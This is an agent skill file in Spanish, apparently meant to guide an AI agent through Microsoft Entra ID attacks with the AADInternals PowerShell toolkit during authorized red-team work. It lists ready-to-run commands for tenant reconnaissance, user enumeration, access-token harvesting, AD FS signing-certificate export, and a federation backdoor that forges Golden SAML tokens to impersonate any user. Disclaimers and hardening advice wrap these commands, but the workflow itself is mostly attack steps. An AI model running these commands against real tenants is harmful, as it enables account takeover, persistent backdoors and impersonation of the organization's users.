---
name: auditoría-de-entra-id-con-aadinternals
description: Dirige el toolkit PowerShell AADInternals para realizar reconocimiento de inquilino Microsoft Entra ID, adquisición de tokens de acceso en múltiples APIs de Microsoft, y pruebas de backdoor de federación/AD FS (Golden SAML, T1606.002) con fines defensivos. Úsalo durante evaluaciones autorizadas de red-team para mapear la superficie de ataque externa o verificar si los certificados de firma de AD FS resisten el Golden SAML.
domain: cybersecurity
subdomain: identity-access-management
tags:
- aadinternals
- entra-id
- azure-ad
- saml-token-forgery
- federation-backdoor
- token-manipulation
- adfs
- red-team
nist_csf:
- ID.AM-03
mitre_attack:
- T1606.002
---
# Auditoría de Entra ID con AADInternals

> **Aviso Legal:** Esta habilidad es para pruebas de seguridad autorizadas, compromisos de red-team y fines educativos únicamente. AADInternals puede forjar tokens SAML e instalar backdoors de federación que otorguen persistencia mediante impersonación de cualquier usuario del inquilino. Úsalo solo contra inquilinos que tú poseas o para los cuales tengas autorización escrita explícita (reglas de engagement) para probar. Su uso no autorizado viola la Ley de Fraude Informático y Abuso y leyes equivalentes.

## Descripción general

AADInternals es el toolkit PowerShell más completo para ataques/administración ofensiva en Microsoft Entra ID (anteriormente Azure AD), Azure AD Connect y Active Directory Federation Services (AD FS), desarrollado por Dr. Nestori Syynimaa (Gerenios / Secureworks). Exponer cientos de cmdlets (todos con prefijo `AADInt`) que cubren reconocimiento externo sin autenticación, adquisición de tokens de acceso para cada API de Microsoft, manipulación del directorio, ataques a AD FS/PTA y la técnica más famosa: **backdoors de federación** que abusan del camino `Set-MsolDomainFederationSettings` / `ConvertTo-AADIntBackdoor` para permitir que un atacante que controle el dominio federado `IssuerUri` mintee tokens SAML arbitrarios — mapeando a la técnica MITRE ATT&CK **T1606.002 (Forge Web credenciales: Tokens SAML)**, la misma clase de técnica usada en las intrusiones SolarWinds (Golden SAML).

La herramienta separa capacidades por posición requerida. `Invoke-AADIntReconAsOutsider` y `Get-AADIntLoginInformation` no requieren credenciales — consultan endpoints públicos (`getuserrealm`, configuración OpenID, autodiscover) para revelar dominios verificados, ID del inquilino, tipo de federación, marca y si SSO Desktop/Seamless está habilitado. Con un foothold, `Get-AADIntAccessTokenFor*` adquiere tokens para Azure AD Graph, Microsoft Graph, Exchange Online, SharePoint, Azure Core Management y más, opcionalmente almacenándolos para que los cmdlets posteriores los reutilicen. Con Global Administrator (o una cuenta sincronizada de AD Connect), el toolkit puede leer secretos del directorio, manipular usuarios y establecer un backdoor de federación.

Esta habilidad dirige AADInternals mediante una lente de validación defensiva: confirma qué puede aprender un atacante externo, qué alcance tiene un token de baja privilegio y si la configuración de federación/AD FS permitiría Golden SAML — generando evidencia y recomendaciones de hardening.

## Cuándo usarlo

- Durante una evaluación autorizada de Entra ID / Microsoft 365 como red-team o assumed-breach
- Para enumerar la superficie de ataque externa (dominios verificados, tipo de federación, SSO) antes de ataques con credenciales
- Para validar si los certificados de firma de AD FS son protegidos contra Golden SAML
- Para probar adquisición y replay de tokens en múltiples APIs de Microsoft first-party
- Cuando se están construyendo detecciones (en combinación con la habilidad de búsqueda de logs de Graph para blue-team) y necesitas telemetría real de AADInternals

## Requisitos previos

- Autorización escrita que cubra pruebas de ataques de identidad y backdoors de federación
- Host Windows con PowerShell 5.1+ (o PowerShell 7 en el subconjunto compatible)
- Para pruebas de backdoor/federación: Global Administrator (o equivalente) en el inquilino objetivo, dentro del alcance según las ROE
- Instalar el módulo desde la Galería de PowerShell:
  ```powershell
  Install-Module AADInternals -Scope CurrentUser
  Import-Module AADInternals
  # Cross-platform AsOutsider-only reimplementation (no creds) is also available:
  #   https://github.com/synacktiv/AADOutsider-py
  ```
- Familiaridad con SAML/WS-Federation, tokens OAuth y Azure AD Connect

## Objetivos

- Realizar reconocimiento sin autenticación del inquilino y enumerar dominios verificados, ID del inquilino y tipo de federación
- Adquirir y cachear tokens de acceso para APIs first-party de Microsoft
- Enumerar usuarios/grupos/roles con un token autenticado
- Probar el camino de backdoor de federación / Golden SAML en forma controlada y autorizada
- Documentar exposición y entregar recomendaciones de hardening (protección de certificados de firma, supervisión de federación)

## Mapeo de MITRE ATT&CK

| ID | Técnica | Aplicación en esta habilidad |
|----|---------|-----------------------------|
| T1606.002 | Forge Web credenciales: Tokens SAML | `ConvertTo-AADIntBackdoor` + `New-AADIntSAMLToken` forjan tokens SAML para usuarios arbitrarios mediante un dominio federado controlado (Golden SAML) |

Técnicas relacionadas: **T1087.004** Cuenta Discovery: Cuenta en la nube (recon), **T1528** Steal Application Access Token (adquisición de tokens), **T1556.007** Modify Authentication Process: Hybrid Identity (backdoors de federación/PTA).

## Flujo de trabajo

### Paso 1: Reconocimiento externo sin autenticación
No se requieren credenciales. Identificar dominios verificados, ID del inquilino, tipo de federación, marca y estado SSO.

```powershell
# Full outsider recon for a domain (table output)
Invoke-AADIntReconAsOutsider -DomainName "target.com" | Format-Table

# Login/realm details: federation vs managed, AuthURL, brand
Get-AADIntLoginInformation -Domain "target.com"

# Tenant GUID
Get-AADIntTenantID -Domain "target.com"
```

### Paso 2: Enumeración de usuarios externos (opcional, ruidoso)
Validar si los nombres de usuario existen mediante los endpoints GetCredentialType / autologon.

```powershell
# Supply a list of candidate UPNs to test existence
Invoke-AADIntUserEnumerationAsOutsider -UserName "user1@target.com"
# Or pipe many:
Get-Content .\users.txt | Invoke-AADIntUserEnumerationAsOutsider
```

### Paso 3: Adquirir y cachear tokens de acceso
Con credenciales válidas (o mediante prompt interactivo), obtener tokens para las APIs que necesites. `-SaveToCache` permite que otros cmdlets reutilicen el token automáticamente.

```powershell
# Azure AD Graph (legacy graph.windows.net) token, cached
Get-AADIntAccessTokenForAADGraph -SaveToCache

# Microsoft Graph (graph.microsoft.com)
$mg = Get-AADIntAccessTokenForMSGraph

# Exchange Online
$exo = Get-AADIntAccessTokenForEXO
```

### Paso 4: Enumeración autenticada del directorio
Mediante un token caché/adquirido, leer objetos del directorio para mapear privilegios.

```powershell
# Global tenant info (uses cached AAD Graph token)
Get-AADIntTenantDetails

# Enumerate users and look for privileged / synced accounts
Get-AADIntUsers | Select-Object UserPrincipalName, DirSyncEnabled, ImmutableId
```

### Paso 5: Inspección de configuración de federación / AD FS
Determinar si el inquilino usa dominios federados y dónde residen las claves de firma de tokens — requisito previo para Golden SAML.

```powershell
# If you have access to the AD FS server, export the token-signing certificate
Export-AADIntADFSSigningCertificate -Path .\adfs_signing.pfx
# Read AD FS configuration / encryption keys (on the AD FS box or via DKM)
Get-AADIntADFSConfiguration -Server adfs.target.com
```

### Paso 6: Backdoor de federación / Golden SAML (solo autorizado)
Convertir un dominio en un backdoor al establecer un `IssuerUri` conocido, luego forjar un token SAML para un usuario objetivo mediante el `ImmutableId` del dominio. **Solo en un inquilino controlado con autorización explícita.**

```powershell
# Requires a Global Admin token (AAD Graph) cached in Step 3
ConvertTo-AADIntBackdoor -DomainName "backdoor.target.com"
# Output includes the IssuerUri to reuse when forging tokens.

# Forge a SAML token impersonating a user (ImmutableId from Get-AADIntUsers)
$saml = New-AADIntSAMLToken -ImmutableID "UQ989+t6fEq9/0ogYtt1pA==" `
    -Issuer "http://backdoor.target.com/adfs/services/trust/" -UseBuiltInCertificate

# Use the forged token to open a portal session as the impersonated user
Open-AADIntOffice365Portal -SAMLToken $saml
```

### Paso 7: Documentar exposición y hardening
Capturar exactamente qué reconoció, qué tokens/APIs fueron accesibles y si el camino de backdoor/Golden SAML tuvo éxito. Recomendar: proteger certificados de firma de AD FS (HSM, acceso restringido a DKM), alertas por nuevos/cambios en trusts de federación, supervisar `Set-DomainAuthentication`/`Set-MsolDomainFederationSettings` y migrar donde sea posible a autenticación gestionada (cloud).

## Herramientas y recursos

| Recurso | Propósito | Fuente |
|----------|---------|--------|
| AADInternals | Toolkit de ataques/administración para Entra ID / AD FS | https://github.com/Gerenios/AADInternals |
| Documentación de AADInternals | Referencia de cmdlets y escritos técnicos | https://aadinternals.com/aadinternals/ |
| AADOutsider-py | Reimplementación cross-platform de AsOutsider | https://github.com/synacktiv/AADOutsider-py |
| Fondo de Golden SAML | Escrito técnico sobre la técnica de backdoor de federación | https://aadinternals.com/post/aadbackdoor/ |
| MITRE T1606.002 | Forge Web credenciales: Tokens SAML | https://attack.mitre.org/techniques/T1606/002/ |

## Referencia rápida de cmdlets

| Cmdlet | Posición | Propósito |
|--------|----------|---------|
| `Invoke-AADIntReconAsOutsider` | Ninguno | Dominios verificados, ID del inquilino, tipo de federación, SSO |
| `Get-AADIntLoginInformation` | Ninguno | Detalles de realm/login para un dominio |
| `Get-AADIntTenantID` | Ninguno | GUID del inquilino |
| `Invoke-AADIntUserEnumerationAsOutsider` | Ninguno | Validar existencia de usuario |
| `Get-AADIntAccessTokenForAADGraph` | Credenciales | Token de Azure AD Graph (`-SaveToCache`) |
| `Get-AADIntAccessTokenForMSGraph` | Credenciales | Token de Microsoft Graph |
| `Get-AADIntAccessTokenForEXO` | Credenciales | Token de Exchange Online |
| `Get-AADIntUsers` | Token | Enumerar usuarios del directorio |
| `ConvertTo-AADIntBackdoor` | Administrador Global | Convertir un dominio en backdoor de federación |
| `New-AADIntSAMLToken` | Backdoor | Forjar token SAML para un usuario (Golden SAML) |
| `Open-AADIntOffice365Portal` | Token SAML | Abrir sesión en portal como el usuario impersonado |

## Criterios de validación

- [ ] Reconocimiento externo completado; dominios verificados, ID del inquilino y tipo de federación registrados
- [ ] Enumeración de usuarios probada (o documentada como fuera de alcance)
- [ ] Tokens de acceso adquiridos y cacheados para al menos una API de Microsoft
- [ ] Enumeración autenticada del directorio realizada (usuarios/roles, cuentas sincronizadas notadas)
- [ ] Configuración de federación / AD FS evaluada para exposición de claves de firma
- [ ] Camino de backdoor / Golden SAML probado en un inquilino controlado con autorización o documentado como fuera de alcance
- [ ] Exposición documentada con impacto concreto
- [ ] Recomendaciones de hardening entregadas (protección de certificados, supervisión de federación, migración a autenticación gestionada)